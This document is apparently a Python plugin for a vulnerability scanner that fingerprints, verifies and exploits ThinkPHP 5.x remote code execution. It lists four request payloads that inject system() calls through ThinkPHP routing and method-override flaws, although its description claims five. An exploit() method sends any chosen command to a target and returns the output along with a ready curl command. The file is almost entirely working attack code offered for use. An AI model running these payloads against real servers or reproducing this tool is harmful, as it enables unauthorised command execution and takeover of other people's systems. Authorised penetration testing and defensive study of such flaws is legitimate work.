"""
ThinkPHP 5.x RCE 验证插件
来源: E:\tools\03-漏洞利用\CMS与框架\thinkphp_exp
"""
import urllib.request
import urllib.error
from plugins.base import BasePlugin, CheckResult, VerifyResult, ExploitResult


class ThinkPHPRCEPlugin(BasePlugin):
    name = "thinkphp_rce"
    description = "ThinkPHP 5.x RCE（5个payload变体）"
    keywords = ["ThinkPHP", "thinkphp"]
    fingerprints = keywords
    severity = "critical"
    can_exploit = True

    def _req(self, url, method="GET", data=None, timeout=None):
        t = timeout or self.timeout
        headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}
        if data and isinstance(data, str):
            data = data.encode()
        try:
            req = urllib.request.Request(url, data=data, headers=headers, method=method)
            resp = urllib.request.urlopen(req, timeout=t)
            return resp.status, resp.read().decode("utf-8", "ignore")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "ignore")
        except Exception:
            return 0, ""

    PAYLOADS = [
        {
            "path": "/index.php?s=index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=CMD",
            "method": "GET",
        },
        {
            "path": "/index.php?s=captcha",
            "method": "POST",
            "data": "_method=__construct&filter[]=system&method=GET&server[REQUEST_METHOD]=CMD",
        },
        {
            "path": "/index.php?s=index/index/index",
            "method": "POST",
            "data": "a=CMD",
            "headers": {"X-Forwarded-Host": "a:1:{i:0;CMD;}"},
        },
        {
            "path": "/index.php/index/index/index",
            "method": "POST",
            "data": "_method=display&templateFile=CMD",
        },
    ]

    def check(self, target, profile):
        url = target.rstrip("/")
        for check_path in ["/thinkphp/logo.png", "/public/static/", "/index.php?s=1"]:
            status, body = self._req(url + check_path)
            if status == 200 and ("ThinkPHP" in body or len(body) > 50):
                return CheckResult(
                    vulnerable=True,
                    confidence=0.6,
                    reason=f"路径 {check_path} 返回 HTTP {status}",
                    detail=f"响应长度: {len(body)} 字节",
                )
        return CheckResult(vulnerable=False)

    def verify(self, target, profile):
        url = target.rstrip("/")
        test_cmd = "echo VULN_VERIFY_OK"

        for payload in self.PAYLOADS:
            target_url = url + payload["path"].replace("CMD", test_cmd)
            data = payload.get("data", "").replace("CMD", test_cmd) if payload.get("data") else None
            method = payload.get("method", "GET")
            curl_url = url + payload["path"].replace("CMD", "id")

            status, body = self._req(target_url, method=method, data=data)
            if "VULN_VERIFY_OK" in body:
                return VerifyResult(
                    vulnerable=True,
                    confidence=0.95,
                    response=body.strip()[:300],
                    curl_command=f"curl -s '{curl_url}'",
                    screenshot_hint="响应中包含命令输出，截取 curl 命令 + 输出",
                )
        return VerifyResult(vulnerable=False)

    def exploit(self, target, cmd):
        url = target.rstrip("/")
        for payload in self.PAYLOADS:
            target_url = url + payload["path"].replace("CMD", cmd)
            data = payload.get("data", "").replace("CMD", cmd) if payload.get("data") else None
            method = payload.get("method", "GET")
            status, body = self._req(target_url, method=method, data=data)
            if body.strip() and not body.startswith("<!DOCTYPE"):
                return ExploitResult(
                    success=True, output=body.strip()[:500],
                    curl_command=f"curl -s '{target_url}'",
                )
        return ExploitResult(success=False, output="", curl_command="")
